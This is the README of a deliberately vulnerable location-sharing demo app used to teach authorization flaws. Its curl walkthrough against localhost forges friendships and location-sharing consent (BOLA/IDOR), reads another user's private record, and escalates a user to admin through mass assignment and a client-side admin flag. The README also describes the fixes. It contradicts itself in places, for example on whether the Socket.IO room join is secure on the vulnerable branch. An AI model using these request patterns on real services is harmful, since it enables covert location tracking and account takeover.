# GeoTrace &mdash; IDOR/BOLA & privilege escalation demo

A tiny Life360-style location-sharing app, built in two versions on two
branches so you can flip between them live in a demo:

- **`main`** &mdash; vulnerable build, for showing the attacks
- **`fixed`** &mdash; same app, with ownership checks added, for showing the fix

Stack: Node + Express + Socket.IO on the backend, plain HTML/JS + Leaflet on
the frontend, an in-memory/JSON-file store standing in for the Neon/Postgres
DB (swap `server/db.js` for a real Postgres client later &mdash; every
function in it returns plain JS objects, nothing else depends on storage).

## Setup

```
npm install
npm run seed      # creates data.json with demo accounts
npm start          # http://localhost:3000
```

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

Open two browser profiles (or one normal + one incognito) and log in as
`alice` in one and `bob` in the other to role-play victim/attacker, or just
drive the attacks with `curl`/devtools as shown below &mdash; that's actually
closer to how a real attacker would do it, since the UI itself never sends
someone else's id.

## How the app is *supposed* to work

- Log in (`login.html`) &mdash; plain username/password check against the
  users table, no external auth provider.
- Search for friends (`search.html`) and add them.
- Your profile (`profile.html`) lists your friends and lets you toggle,
  per-friend, whether you share your live location with them. A "Start
  sharing" button uses `navigator.geolocation.watchPosition` and streams
  your coordinates over a Socket.IO room named `location-<yourId>`.
- Viewing a friend's page (`view.html?id=...`) offers a "View live location"
  button, which (if that friend has shared with you) fetches their last
  known position and joins their Socket.IO room for live updates on a
  Leaflet map.

Every one of those actions is implemented as a normal REST call that takes
the acting user's id from the **URL path or request body**, e.g.
`POST /api/users/:id/friends`, `POST /api/users/:id/share`. On `main`, two
of those routes check that *someone* is logged in, but never check that the
id in the URL matches the id of the session making the call. That's the
bug, and it's the same shape as most real-world BOLA findings: a
correctly-written feature, with one missing comparison.

Importantly, the *read* side (`GET /api/users/:id/location`, and the
Socket.IO `join-location` handler) is **not** the vulnerability on either
branch &mdash; both correctly enforce the real business rule (you must be
the owner, or be both a friend of theirs and in their `sharingWith` list)
even on `main`. A true stranger who never touches Alice's account at all
is refused, and so is Bob if he's only done one of the two steps below.
The vulnerability is narrowly that the two *write* endpoints
(`/friends`, `/share`) let an attacker forge both halves of that rule
using someone else's id, so the honest-looking check on the read side ends
up being satisfied by forged data instead of a real friendship and a real
consent click.

## The attack walkthrough (branch: `main`)

All of these use Bob's own valid session &mdash; he is never unauthenticated,
and his own role never changes until step 3. This is why it's *horizontal*
privilege escalation (steps 1&ndash;2) plus a separate *vertical* one (step 3).

```bash
# Log in as yourself (Bob) and as Alice, to get real session cookies
curl -s -c bob.jar   -X POST localhost:3000/api/login -d '{"username":"bob","password":"bobpw"}'   -H 'Content-Type: application/json'
curl -s -c alice.jar -X POST localhost:3000/api/login -d '{"username":"alice","password":"alicepw"}' -H 'Content-Type: application/json'

# 1) BOLA: Bob adds himself to ALICE's friend list, using Bob's own session
#    but Alice's id in the URL. Alice never clicked anything.
curl -s -b bob.jar -X POST localhost:3000/api/users/1/friends \
  -H 'Content-Type: application/json' -d '{"friendId":2}'

# 2) BOLA: Bob forces ALICE to start sharing her location WITH Bob.
curl -s -b bob.jar -X POST localhost:3000/api/users/1/share \
  -H 'Content-Type: application/json' -d '{"friendId":2,"share":true}'

# 3) BOLA read: Bob reads Alice's full private record (location, friends,
#    role) directly, with no dependency on steps 1-2 at all.
curl -s -b bob.jar localhost:3000/api/users/1

# 4) Mass assignment -> vertical privesc: Bob promotes himself to admin.
curl -s -b bob.jar -X PATCH localhost:3000/api/users/2 \
  -H 'Content-Type: application/json' -d '{"role":"admin"}'

# 5) BFLA: the "admin" endpoint is gated by a client-supplied query flag.
curl -s -b bob.jar "localhost:3000/api/admin/users?admin=true"
```

At the end of this, Alice has a friend she never approved, is silently
broadcasting her live location to Bob, and Bob has made himself an admin
&mdash; and nothing in the app ever notified Alice or logged what happened.
That absence of an audit trail is itself part of the lesson: a correct fix
usually pairs the authorization check with logging/notification of
sensitive changes.

For the Socket.IO angle: rooms are named `location-<id>` with the id being
the same small sequential integer as everywhere else, and the server joins
any socket to any room on request (`join-location`), so a client can
subscribe to `location-1` without ever having been granted access by Alice.

## The fix (branch: `fixed`)

```
git checkout fixed
npm install && npm run seed && npm start
```

Same routes, same URLs, same request shapes &mdash; the frontend code doesn't
change at all. What changes is that every handler now compares the id in
the request to `req.session.userId` (or checks the real sharing list)
before acting:

- `POST /api/users/:id/friends` and `POST /api/users/:id/share` now require
  `:id === req.session.userId` &mdash; you can only edit your own friend list
  and your own sharing preferences, never someone else's by swapping the id.
- `GET /api/users/:id` returns the full private record only when
  `:id === req.session.userId`; for anyone else it returns just the public
  fields (id, username, displayName).
- `GET /api/users/:id/location` returns coordinates only if the caller is
  the owner or is present in that user's `sharingWith` list.
- `PATCH /api/users/:id` requires `:id === req.session.userId` and
  whitelists which fields a user can set on themselves (`displayName`
  only) &mdash; `role` and `password` can no longer be set this way at all,
  closing the mass-assignment path.
- `GET /api/admin/users` checks the *session's* stored role server-side
  instead of a client-supplied query flag.
- The Socket.IO `join-location` handler checks the connecting session
  against the target's `sharingWith` list before joining the room.

Re-run the same `curl` walkthrough against the `fixed` branch and every step
now fails with `403 Forbidden`, while the legitimate flows (searching,
adding your own friends, sharing your own location) still work exactly as
before.

## Notes for your writeup

- Passwords are stored and compared in plaintext on purpose, to keep the
  demo minimal &mdash; call this out separately from the IDOR/BOLA findings,
  it's a different vulnerability class (improper credential storage) and a
  real fix would hash with bcrypt/argon2.
- Session cookies are the unsigned default from `express-session` with a
  hardcoded secret; fine for a local demo, not for anything deployed.
- The in-memory/JSON store is a stand-in for Neon Postgres; swapping it out
  doesn't touch the vulnerability or the fix, since the bug lives entirely
  in the route handlers, not the storage layer.
